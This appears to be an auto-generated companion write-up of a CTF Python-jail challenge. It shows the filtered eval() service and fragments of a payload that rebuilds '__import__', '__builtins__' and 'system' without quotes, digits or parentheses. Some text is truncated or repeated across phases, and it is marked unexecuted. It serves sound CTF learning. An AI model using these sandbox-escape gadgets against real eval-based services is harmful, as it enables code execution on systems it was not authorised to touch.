# jailincpython

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-A0EC1A3B7003EB73`
> Repository: hax1ng/pwnsec-ctf-2026
> Original path: misc/jailincpython/README.md
> Source: https://github.com/hax1ng/pwnsec-ctf-2026/blob/e318d219c0b701ff6bdc9200d79ac90f264a12c7/misc/jailincpython/README.md
> License: not stated
> Validation: unverified
> Verification: imported
> Category: miscellaneous

**Category:** `miscellaneous`
**Subcategory:** `ai_prompt_injection`
**Platform:** Pwnsec CTF 2026
**Difficulty:** 

## Description

Some say this jail is impossible. Everything useful is banned. @Muhammed We're handed a tiny Python service (main.py) that drops our input straight into eval() — but only after running it through a brutal filter. The attachment came as jailincpython.zip (archive password: <REDACTED_SECRET>

## Concept

Reproduce the documented solution for jailincpython and recover the flag.

## Objective

Reproduce the documented solution for jailincpython and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently executed. Static parse check: 3/4 snippets parsed; none executed.

## Indicators

- Initial Analysis
- Exploitation
- Exploitation (command 2)
- Exploitation (command 3)

## Tools

python, strings, file

## Phases

### analysis: Initial Analysis

The whole challenge fits in a few lines. Here's the heart of main.py: So what's actually banned? Reading the regex and the extra checks: No quotes (' or ") — can't write string literals. No digits 0-9 — can't type numbers. No parentheses ( ) — can't make ordinary function calls. No nested square brackets — [ can't contain another [. At most two . characters in the whole payload. Max 800 characters, ASCII only. builtins is replaced by a dict that only contains hint_A (an empty class) and hint_B (

```python
pattern = re.compile(
    r'^(?:[^\[\]"\'0-9()]+|\[[^\[\]"\'0-9()]*\])*$'
)

class hint_A():
    ...

hint_B = "%jailincpython"

user_input = input("~ ")
if (not bool(pattern.fullmatch(user_input))
    or user_input.count('.') > 2
    or not user_input.isascii()
    or len(user_input) > 800):
    print("Nope!!")
    exit()

print(eval(user_input, {'globals': {}, '__builtins__': {"hint_A": hint_A, "hint_B": hint_B}}, {}))
```

### exploitation: Exploitation

The full generated expression lives in payload.txt (795 chars, exactly two dots, passes the regex). It has three comma-joined parts: Part 1 — build the toolkit. A big {...} set of walrus assignments (:=) that create the numbers, the %c formatter, every needed character, and the dynamic strings: Part 2 — seed the call gadget. A comprehension that stores a generic getter lambda into globals for each key, priming our little state table: Part 3 — the nine-stage call chain. The outer comprehension it

```python
t:=True, F:=False, a:=t+t, b:=a+t, c:=a+a, f:=b+c, g:=c+c,   # small ints
v:=b<<f-a, v:=v-t,                                           # 95
M:=hint_B[::f],                                              # "%c"
H:=M%n, J:=M%n, ...,                                         # '/', '.', '*', ' ', '_', letters
x:=U*a+R+E+D+W+hint_B[f]+E+U+E+M%v+U*a,                       # "__reduce_ex__"
y:=U*a+B+W+I+hint_B[c]+T+I+hint_B[-t]+S+U*a,                  # "__builtins__"
o:=U*a+I+K+hint_B[g]+O+R+T+U*a,                              # "__import__"
w:=S+hint_B[~c]+S+T+E+K                                       # "system"
```

**Expected:** {i:=~F for p in {lambda j:j.__getattribute__} for q in hint_B[:g+a]
        for globals[q] in {p} if [j:=p]}
...
0000000 073560 071556 061545 034573 062061 034062 031545 062541
0000020 062466 033067 032065 076541 000012
0000031

### exploitation: Exploitation (command 2)

The full generated expression lives in payload.txt (795 chars, exactly two dots, passes the regex). It has three comma-joined parts: Part 1 — build the toolkit. A big {...} set of walrus assignments (:=) that create the numbers, the %c formatter, every needed character, and the dynamic strings: Part 2 — seed the call gadget. A comprehension that stores a generic getter lambda into globals for each key, priming our little state table: Part 3 — the nine-stage call chain. The outer comprehension it

```python
words = re.findall(rb'(?m)^\d{7}((?: [0-7]{6})+)$', out)
raw = b''.join(struct.pack('<H', int(w, 8)) for line in words for w in line.split())
match = re.search(rb'pwnsec\{[^}\n]+\}', raw)
```

**Expected:** {i:=~F for p in {lambda j:j.__getattribute__} for q in hint_B[:g+a]
        for globals[q] in {p} if [j:=p]}
...
0000000 073560 071556 061545 034573 062061 034062 031545 062541
0000020 062466 033067 032065 076541 000012
0000031

### exploitation: Exploitation (command 3)

The full generated expression lives in payload.txt (795 chars, exactly two dots, passes the regex). It has three comma-joined parts: Part 1 — build the toolkit. A big {...} set of walrus assignments (:=) that create the numbers, the %c formatter, every needed character, and the dynamic strings: Part 2 — seed the call gadget. A comprehension that stores a generic getter lambda into globals for each key, priming our little state table: Part 3 — the nine-stage call chain. The outer comprehension it

```bash
python3 solve.py CHALLENGE_HOST
```

**Expected:** {i:=~F for p in {lambda j:j.__getattribute__} for q in hint_B[:g+a]
        for globals[q] in {p} if [j:=p]}
...
0000000 073560 071556 061545 034573 062061 034062 031545 062541
0000020 062466 033067 032065 076541 000012
0000031

### flag_recovery: Flag

Perform the documented Flag step.

Documented artifact:
<REDACTED_FLAG>

## Lessons Learned

- A pyjail is never "impossible" — the right question is *"which legal syntax still performs hidden operations?"* not *"how do I type open('/flag')?"*.
- Reusable gadgets: True/False → numbers, %c → arbitrary characters, class_getitem → parenthesis-free calls, for x in {...} → assignment, lambda defaults → side effects.
- str.reduce_ex(2)[0].builtins is a classic bridge from a stripped builtins back to the real one.
- Odd-looking constants handed to you (like "%jailincpython") are usually hints — here it hid both the %c formatter and useful letters.

## Source

- Repository: `hax1ng/pwnsec-ctf-2026`
- Path: `misc/jailincpython/README.md`
- Commit: `e318d219c0b701ff6bdc9200d79ac90f264a12c7`
- URL: https://github.com/hax1ng/pwnsec-ctf-2026/blob/e318d219c0b701ff6bdc9200d79ac90f264a12c7/misc/jailincpython/README.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
